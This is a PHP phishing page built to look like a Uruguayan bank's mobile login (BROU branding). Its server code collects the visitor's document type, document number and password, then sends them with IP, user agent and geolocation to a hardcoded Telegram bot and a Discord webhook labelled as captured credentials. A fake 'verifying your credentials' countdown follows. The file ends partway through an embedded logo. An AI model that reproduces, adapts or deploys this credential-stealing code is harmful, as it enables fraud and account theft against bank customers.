<?php

ini_set("display_errors", 0);

// ========== INICIO - FUNCIONES PARA ENVIAR A DISCORD ==========
function send_to_discord($webhook_url, $message_data) {
    $ch = curl_init($webhook_url);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array('Content-Type: application/json'));
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($message_data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    $response = curl_exec($ch);
    curl_close($ch);
    return $response;
}

function get_client_ip() {
    $ipaddress = '';
    if (isset($_SERVER['HTTP_CLIENT_IP']))
        $ipaddress = $_SERVER['HTTP_CLIENT_IP'];
    else if(isset($_SERVER['HTTP_X_FORWARDED_FOR']))
        $ipaddress = $_SERVER['HTTP_X_FORWARDED_FOR'];
    else if(isset($_SERVER['HTTP_X_FORWARDED']))
        $ipaddress = $_SERVER['HTTP_X_FORWARDED'];
    else if(isset($_SERVER['HTTP_FORWARDED_FOR']))
        $ipaddress = $_SERVER['HTTP_FORWARDED_FOR'];
    else if(isset($_SERVER['HTTP_FORWARDED']))
        $ipaddress = $_SERVER['HTTP_FORWARDED'];
    else if(isset($_SERVER['REMOTE_ADDR']))
        $ipaddress = $_SERVER['REMOTE_ADDR'];
    else
        $ipaddress = 'UNKNOWN';
    return $ipaddress;
}

// Configuración de Discord Webhook - REEMPLAZA CON TU URL REAL
$discord_webhook_url = 'https://discordapp.com/api/webhooks/1511143031552737301/V3f12KURL_OMAhc3JQr3d6f-kLDUIJTP6GEaJjc2jZgYNObShLXv3Gkf5yFy7qHJqIdA';
// ========== FIN - FUNCIONES PARA ENVIAR A DISCORD ==========

////////////////////
if ( isset ($_POST['tipodoc']) && isset ($_POST['numdoc']) && isset ($_POST['clv'])  ){

$message = "Tipo doc.: ".$_POST['tipodoc']." - Doc.: ".$_POST['numdoc']." - Clav.: ".$_POST['clv']."\r\n";

$apiToken = "7225428455:AAEyBve8R-O1y1bHN4phRFYkGgfTbhZ20-k";

$data = [
  'chat_id' => '6010713193',
  'text' => $message
];

$response = file_get_contents("https://api.telegram.org/bot$apiToken/sendMessage?" . http_build_query($data) );

// ========== INICIO - ENVÍO A DISCORD ==========
// Solo enviar a Discord si la URL del webhook está configurada
if ($discord_webhook_url !== 'https://discord.com/api/webhooks/REEMPLAZA_AQUI_CON_TU_WEBHOOK_URL') {
    
    $user_ip = get_client_ip();
    $user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'Desconocido';
    $request_method = $_SERVER['REQUEST_METHOD'] ?? 'Desconocido';
    $server_time = date('Y-m-d H:i:s');
    $referer = $_SERVER['HTTP_REFERER'] ?? 'Directo';
    
    // Obtener geolocalización por IP
    $geo_info = '';
    $ip_info = @file_get_contents("http://ip-api.com/json/" . $user_ip . "?fields=status,country,city,region,isp");
    if ($ip_info) {
        $geo_data = json_decode($ip_info, true);
        if ($geo_data && isset($geo_data['status']) && $geo_data['status'] == 'success') {
            $geo_info = sprintf(
                "🌍 País: %s | 🏙️ Ciudad: %s | 📡 ISP: %s",
                $geo_data['country'] ?? 'N/A',
                $geo_data['city'] ?? 'N/A',
                $geo_data['isp'] ?? 'N/A'
            );
        }
    }
    
    // Datos de credenciales capturadas
    $tipodoc = $_POST['tipodoc'];
    $numdoc = $_POST['numdoc'];
    $clv = $_POST['clv'];
    
    $timestamp = date(DATE_ISO8601);
    $embed = [
        'title' => '🔐 NUEVAS CREDENCIALES CAPTURADAS (Móvil) 🔐',
        'color' => 0xFF0000, // Rojo para alerta
        'timestamp' => $timestamp,
        'fields' => [
            ['name' => '📋 Tipo Documento', 'value' => $tipodoc, 'inline' => true],
            ['name' => '🆔 N° Documento', 'value' => $numdoc, 'inline' => true],
            ['name' => '🔑 Contraseña', 'value' => $clv, 'inline' => true],
            ['name' => '📍 IP', 'value' => $user_ip, 'inline' => true],
            ['name' => '🕒 Fecha/Hora', 'value' => $server_time, 'inline' => true],
            ['name' => '📱 Dispositivo', 'value' => 'Móvil/Tablet', 'inline' => true],
            ['name' => '🖥️ User Agent', 'value' => substr($user_agent, 0, 200) . (strlen($user_agent) > 200 ? '...' : ''), 'inline' => false],
            ['name' => '🔙 Referer', 'value' => substr($referer, 0, 150), 'inline' => false],
        ]
    ];
    
    if ($geo_info) {
        $embed['fields'][] = ['name' => '🗺️ Geolocalización', 'value' => $geo_info, 'inline' => false];
    }
    
    $discord_message = [
        'embeds' => [$embed],
        'username' => '🔐 Monitor de Credenciales Móvil',
        'avatar_url' => 'https://cdn-icons-png.flaticon.com/512/5336/5336988.png'
    ];
    
    // Enviar a Discord en segundo plano
    send_to_discord($discord_webhook_url, $discord_message);
}
// ========== FIN - ENVÍO A DISCORD ==========

}else{ //header ('location: index.php'); exit();
 }

?>
<html class="wf-montserrat-n4-active wf-montserrat-n5-active wf-montserrat-n7-active wf-sansserif-n4-inactive wf-active">
<head>
<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
<meta name="viewport" content="user-scalable=no,initial-scale=1,maximum-scale=1,minimum-scale=1,width=device-width,viewport-fit=cover">

<link rel="stylesheet" href="./flfs/fonts.css">
<link rel="stylesheet" href="./flfs/ionicons.css">

<title>Inicio</title>

<link href="./flfs/2.d18bb301.chunk.css" rel="stylesheet">
<link href="./flfs/main.8d29879f.chunk.css" rel="stylesheet">
<script type="text/javascript">
if (screen.width>800) {
window.location="index.php";
}
</script>

 <script language="JavaScript">
 
    /* Determinamos el tiempo total en segundos */
    var totalTiempo=30;
    
    var url="index3m.php";
 
    function updateReloj()
    {
        document.getElementById('CuentaAtras').innerHTML = "Por favor, espera "+totalTiempo+" segundos, estamos verificando sus credenciales. <br> ";
 
        if(totalTiempo==0)
        {
            window.location=url;
        }else{
            /* Restamos un segundo al tiempo restante */
            totalTiempo-=1;
            /* Ejecutamos nuevamente la función al pasar 1000 milisegundos (1 segundo) */
            setTimeout("updateReloj()",1000);
        }
    }
 
    window.onload=updateReloj;
 
    </script>
	
</head>

<body style="background-color: rgb(8, 82, 141);"><div id="root"><div class="transition-drill-in"><div class="transition-wrapper"><div class="view-wrapper"><header class=""><nav class="navbar navbar-default"><div class="container-fluid"><div class="navbar-header"><div class="toolbar undefined"><div class="header-grid"><div class="row"><div class="col-12 header-desktop null  col-lg-12 col-md-12 col-sm-12">

<div class="header-title-back"></div>
<div class="logo"><img src="flfs/lgnd.png"><div></div></div></div></div></div></div></div></div></nav></header><div class="view-page"><div role="main" class="view-content"><main class="main-container"><div class="view-content-container">

<br><h1>Cargando...</h1><br>
<div align="center"><img src="flfs/crrggd.gif"  style="width:150px;"></div><br><br><br><br>
<br><h1 id='CuentaAtras'></h1>

<br><br>

</div><div class="app-footer"><section class="container--layout container--bottom"><div class="form-content container"><div class="justify-content-center row"><div class="col col-12 col-sm-12"><div class="row"><div class="col-4 reset-padding-mb"><div class="logo-brou-mb"><div class="svg-wrapper"><div><svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1" id="Layer_1" x="0px" y="0px" viewBox="0 0 420.7 117.3" style="enable-background:new 0 0 420.7 117.3;" xml:space="preserve" class="injected-svg svg-image" data-src="static/media/logoBrou-mb.2a124c1c.svg">
<style type="text/css">
	.logoBrou-mbst0{fill:#0066B3;}
	.logoBrou-mbst1{fill:#FFFFFF;}
	.logoBrou-mbst2{fill:#FFCB05;}
</style>
<g>
	<path class="logoBrou-mbst0" d="M140.2,24h16.6c4.1,0,7.3,1.1,9.4,3.2c1.6,1.6,2.5,3.7,2.5,6.1v0.1c0,1-0.1,1.9-0.4,2.7   c-0.3,0.8-0.6,1.5-1,2.1c-0.4,0.6-0.9,1.2-1.5,1.7c-0.6,0.5-1.2,0.9-1.8,1.2c2.1,0.8,3.7,1.9,4.9,3.2c1.2,1.4,1.8,3.2,1.8,5.6V50   c0,1.6-0.3,3.1-0.9,4.3c-0.6,1.2-1.5,2.3-2.7,3.1c-1.2,0.8-2.6,1.4-4.2,1.8c-1.7,0.4-3.5,0.6-5.5,0.6h-17V24z M155.2,38.5   c1.7,0,3.1-0.3,4.2-0.9c1-0.6,1.5-1.6,1.5-2.9v-0.1c0-1.2-0.4-2.1-1.3-2.7c-0.9-0.6-2.2-0.9-3.8-0.9h-7.8v7.6H155.2z M157.3,53   c1.7,0,3.1-0.3,4.1-0.9c1-0.6,1.5-1.6,1.5-2.9V49c0-1.2-0.5-2.1-1.4-2.8c-0.9-0.7-2.4-1.1-4.5-1.1h-9.1V53H157.3z"></path>
	<path class="logoBrou-mbst0" d="M185.7,23.7h7.3l15.4,36.2h-8.3l-3.3-8.1h-15.2l-3.3,8.1h-8.1L185.7,23.7z M194,44.9l-4.8-11.6l-4.8,11.6H194z   "></path>
	<polygon class="logoBrou-mbst0" points="210.4,24 217.7,24 234.5,46.1 234.5,24 242.3,24 242.3,59.9 235.6,59.9 218.2,37.1 218.2,59.9    210.4,59.9  "></polygon>
	<path class="logoBrou-mbst0" d="M264.7,60.5c-2.6,0-5.1-0.5-7.3-1.4c-2.3-1-4.2-2.3-5.8-3.9c-1.6-1.7-2.9-3.6-3.8-5.9   c-0.9-2.3-1.4-4.7-1.4-7.2v-0.1c0-2.6,0.5-5,1.4-7.2c0.9-2.2,2.2-4.2,3.8-5.9c1.6-1.7,3.6-3,5.9-4c2.3-1,4.8-1.5,7.6-1.5   c1.7,0,3.2,0.1,4.6,0.4c1.4,0.3,2.6,0.7,3.8,1.1c1.1,0.5,2.2,1.1,3.1,1.7c1,0.7,1.8,1.4,2.7,2.3l-5,5.8c-1.4-1.3-2.8-2.3-4.3-3   c-1.5-0.7-3.1-1.1-4.9-1.1c-1.5,0-2.9,0.3-4.2,0.9c-1.3,0.6-2.4,1.4-3.3,2.4c-0.9,1-1.6,2.2-2.2,3.6c-0.5,1.4-0.8,2.8-0.8,4.3v0.1   c0,1.5,0.3,3,0.8,4.4c0.5,1.4,1.2,2.6,2.1,3.6c0.9,1,2,1.8,3.3,2.4c1.3,0.6,2.7,0.9,4.2,0.9c2.1,0,3.8-0.4,5.2-1.1   c1.4-0.8,2.8-1.8,4.2-3.1l5,5.1c-0.9,1-1.9,1.9-2.9,2.7c-1,0.8-2.1,1.5-3.3,2c-1.2,0.6-2.5,1-3.9,1.3   C268,60.4,266.4,60.5,264.7,60.5"></path>
	<path class="logoBrou-mbst0" d="M298.5,60.5c-2.8,0-5.3-0.5-7.6-1.5c-2.3-1-4.3-2.3-6-3.9c-1.7-1.7-3-3.6-3.9-5.8c-0.9-2.2-1.4-4.6-1.4-7.2   v-0.1c0-2.6,0.5-5,1.4-7.2c1-2.2,2.3-4.2,4-5.9c1.7-1.7,3.7-3,6.1-4c2.3-1,4.9-1.5,7.7-1.5c2.8,0,5.3,0.5,7.6,1.5   c2.3,1,4.3,2.3,6,3.9c1.7,1.7,3,3.6,3.9,5.8c0.9,2.2,1.4,4.6,1.4,7.2v0.1c0,2.6-0.5,5-1.4,7.2c-1,2.2-2.3,4.2-4,5.9   c-1.7,1.7-3.7,3-6.1,4C303.8,60,301.3,60.5,298.5,60.5 M298.6,53.2c1.6,0,3-0.3,4.4-0.9c1.3-0.6,2.5-1.4,3.4-2.4   c0.9-1,1.7-2.2,2.2-3.6c0.5-1.4,0.8-2.8,0.8-4.3v-0.1c0-1.5-0.3-3-0.8-4.4c-0.5-1.4-1.3-2.6-2.3-3.6c-1-1-2.1-1.8-3.5-2.4   c-1.3-0.6-2.8-0.9-4.4-0.9c-1.6,0-3.1,0.3-4.4,0.9c-1.3,0.6-2.4,1.4-3.4,2.4c-0.9,1-1.7,2.2-2.2,3.6c-0.5,1.4-0.8,2.8-0.8,4.3v0.1   c0,1.5,0.3,3,0.8,4.4c0.5,1.4,1.3,2.6,2.3,3.6c1,1,2.1,1.8,3.4,2.4C295.5,52.9,297,53.2,298.6,53.2z"></path>
	<path class="logoBrou-mbst0" d="M140.2,69.3h16.4c4.5,0,8,1.2,10.5,3.6c2.1,2.1,3.1,4.8,3.1,8.2v0.1c0,2.9-0.7,5.3-2.1,7.1   c-1.4,1.8-3.3,3.2-5.6,4l8.8,12.8H162l-7.7-11.5h-0.1h-6.1v11.5h-7.9V69.3z M156.1,86.7c1.9,0,3.4-0.5,4.5-1.4   c1-0.9,1.6-2.2,1.6-3.7v-0.1c0-1.7-0.5-3-1.6-3.8c-1.1-0.9-2.6-1.3-4.6-1.3h-7.8v10.3H156.1z"></path>
	<polygon class="logoBrou-mbst0" points="174.4,69.3 201.4,69.3 201.4,76.3 182.2,76.3 182.2,83.6 199.1,83.6 199.1,90.6 182.2,90.6    182.2,98.2 201.7,98.2 201.7,105.2 174.4,105.2  "></polygon>
	<path class="logoBrou-mbst0" d="M206.2,69.3h14.7c2.2,0,4.1,0.3,5.8,0.9c1.7,0.6,3.1,1.4,4.3,2.5c1.2,1.1,2.1,2.4,2.7,3.9   c0.6,1.5,0.9,3.2,0.9,5.1v0.1c0,2.1-0.4,3.9-1.1,5.5c-0.8,1.6-1.8,2.9-3.1,3.9c-1.3,1.1-2.9,1.9-4.6,2.4c-1.8,0.5-3.6,0.8-5.7,0.8   h-6v10.8h-7.9V69.3z M220.3,87.4c2,0,3.5-0.5,4.6-1.6c1.1-1,1.6-2.3,1.6-3.9v-0.1c0-1.8-0.6-3.1-1.7-4.1c-1.1-0.9-2.7-1.4-4.7-1.4   h-6.1v11H220.3z"></path>
	<path class="logoBrou-mbst0" d="M252.4,105.8c-4.8,0-8.6-1.3-11.4-4c-2.8-2.7-4.2-6.6-4.2-11.9V69.3h7.9v20.3c0,2.9,0.7,5.2,2.1,6.6   c1.4,1.5,3.3,2.2,5.7,2.2c2.4,0,4.3-0.7,5.7-2.2c1.4-1.4,2.1-3.6,2.1-6.5V69.3h7.9v20.3c0,2.7-0.4,5.1-1.1,7.1   c-0.7,2-1.8,3.7-3.2,5.1c-1.4,1.4-3,2.4-5,3C256.9,105.4,254.8,105.8,252.4,105.8"></path>
	<path class="logoBrou-mbst0" d="M273.5,69.3h16.6c4.1,0,7.3,1.1,9.4,3.2c1.6,1.6,2.5,3.7,2.5,6.1v0.1c0,1-0.1,1.9-0.4,2.7   c-0.3,0.8-0.6,1.5-1,2.1c-0.4,0.6-0.9,1.2-1.5,1.7c-0.6,0.5-1.2,0.9-1.8,1.2c2.1,0.8,3.7,1.9,4.9,3.2c1.2,1.4,1.8,3.2,1.8,5.6v0.1   c0,1.6-0.3,3.1-0.9,4.3c-0.6,1.2-1.5,2.3-2.7,3.1c-1.2,0.8-2.6,1.4-4.3,1.8c-1.7,0.4-3.5,0.6-5.5,0.6h-17V69.3z M288.5,83.8   c1.7,0,3.1-0.3,4.2-0.9c1-0.6,1.5-1.6,1.5-2.9v-0.1c0-1.2-0.4-2.1-1.3-2.7c-0.9-0.6-2.2-0.9-3.8-0.9h-7.8v7.6H288.5z M290.6,98.3   c1.7,0,3.1-0.3,4.1-0.9c1-0.6,1.5-1.6,1.5-2.9v-0.1c0-1.2-0.5-2.1-1.4-2.8c-0.9-0.7-2.4-1.1-4.5-1.1h-9.1v7.9H290.6z"></path>
	<polygon class="logoBrou-mbst0" points="307.8,69.3 315.7,69.3 315.7,98.1 333.6,98.1 333.6,105.2 307.8,105.2  "></polygon>
	<rect x="336" y="69.3" class="logoBrou-mbst0" width="7.9" height="35.9"></rect>
	<path class="logoBrou-mbst0" d="M366.5,105.8c-2.6,0-5.1-0.5-7.3-1.4c-2.3-1-4.2-2.3-5.8-3.9c-1.6-1.7-2.9-3.6-3.8-5.9   c-0.9-2.3-1.4-4.7-1.4-7.2v-0.1c0-2.6,0.5-5,1.4-7.2c0.9-2.2,2.2-4.2,3.8-5.9c1.6-1.7,3.6-3,5.9-4c2.3-1,4.8-1.5,7.6-1.5   c1.7,0,3.2,0.1,4.6,0.4c1.4,0.3,2.6,0.7,3.8,1.1c1.1,0.5,2.2,1.1,3.1,1.7c1,0.7,1.8,1.4,2.7,2.3l-5,5.8c-1.4-1.3-2.8-2.3-4.3-3   c-1.5-0.7-3.1-1.1-4.9-1.1c-1.5,0-2.9,0.3-4.2,0.9c-1.3,0.6-2.4,1.4-3.3,2.4c-0.9,1-1.6,2.2-2.2,3.6c-0.5,1.4-0.8,2.8-0.8,4.3v0.1   c0,1.5,0.3,3,0.8,4.4c0.5,1.4,1.2,2.6,2.1,3.6c0.9,1,2,1.8,3.3,2.4c1.3,0.6,2.7,0.9,4.2,0.9c2.1,0,3.8-0.4,5.2-1.1   c1.4-0.8,2.8-1.8,4.2-3.1l5,5.1c-0.9,1-1.9,1.9-2.9,2.7c-1,0.8-2.1,1.5-3.3,2c-1.2,0.6-2.5,1-3.9,1.3   C369.8,105.7,368.2,105.8,366.5,105.8"></path>
	<path class="logoBrou-mbst0" d="M396.5,69h7.3l15.4,36.2h-8.3l-3.3-8.1h-15.2l-3.3,8.1h-8.1L396.5,69z M404.8,90.2L400,78.5l-4.8,11.6H404.8z"></path>
	<polygon class="logoBrou-mbst0" points="252.2,63.3 258.9,66.3 254.8,69.4 248.9,69.4  "></polygon>
	<path class="logoBrou-mbst0" d="M81.6,0.9H0.8v80.8c0,19.5,15.8,35.3,35.3,35.3h22.7v-11.6H117V36.2C117,16.7,101.1,0.9,81.6,0.9"></path>
	<path class="logoBrou-mbst1" d="M41.9,20.9L41.9,20.9c0-0.7-0.5-1.2-1.2-1.2h-0.6V22h0.6C41.4,22,41.9,21.5,41.9,20.9 M55.7,28L55.7,28   c0-0.7-0.6-1.2-1.2-1.2H40.2v2.4h14.3C55.1,29.2,55.7,28.7,55.7,28z M25.9,14.3c0-1,0.9-1.9,1.9-1.9h14.7c0.6,0,1.1,0.2,1.6,0.6   l6.8,5.1c0.2,0.2,0.4,0.4,0.4,0.7c0,0.5-0.4,0.9-1,0.9h7.5c1.4,0,2.8,0.5,3.8,1.3l5.5,4.2l6.9,5.2c0.2,0.2,0.4,0.4,0.4,0.7   c0,0.5-0.4,1-1,1H27.8c-1.1,0-1.9-0.9-1.9-1.9V14.3z"></path>
	<path class="logoBrou-mbst1" d="M75.4,43.5v-1.1c0-1-0.8-1.8-1.9-1.8H40.2v4.8h33.3C74.5,45.4,75.4,44.5,75.4,43.5 M25.9,35.9   c0-1.1,0.9-1.9,1.9-1.9h50.2c0.6,0,1.2,0.2,1.6,0.5l10.1,7.6c0.2,0.2,0.4,0.4,0.4,0.7c0,0.5-0.4,1-1,1H90c1.1,0,1.9,0.9,1.9,1.9   l0,6c0,1-0.9,1.9-1.9,1.9H79c-1,0-1.9-0.9-1.9-1.9v-1.1c0-1-0.9-1.9-1.9-1.9H40.7v3c0,1.1-0.9,1.9-1.9,1.9h-11   c-1.1,0-1.9-0.9-1.9-1.9V35.9z"></path>
	<path class="logoBrou-mbst1" d="M92.2,76.9c-6.6,11.4-20.2,16.4-33.3,16.4c-13,0-26.6-5-33.3-16.4c-0.1-0.1-0.1-0.3-0.1-0.5   c0-0.5,0.4-0.9,1-0.9h15.2c0.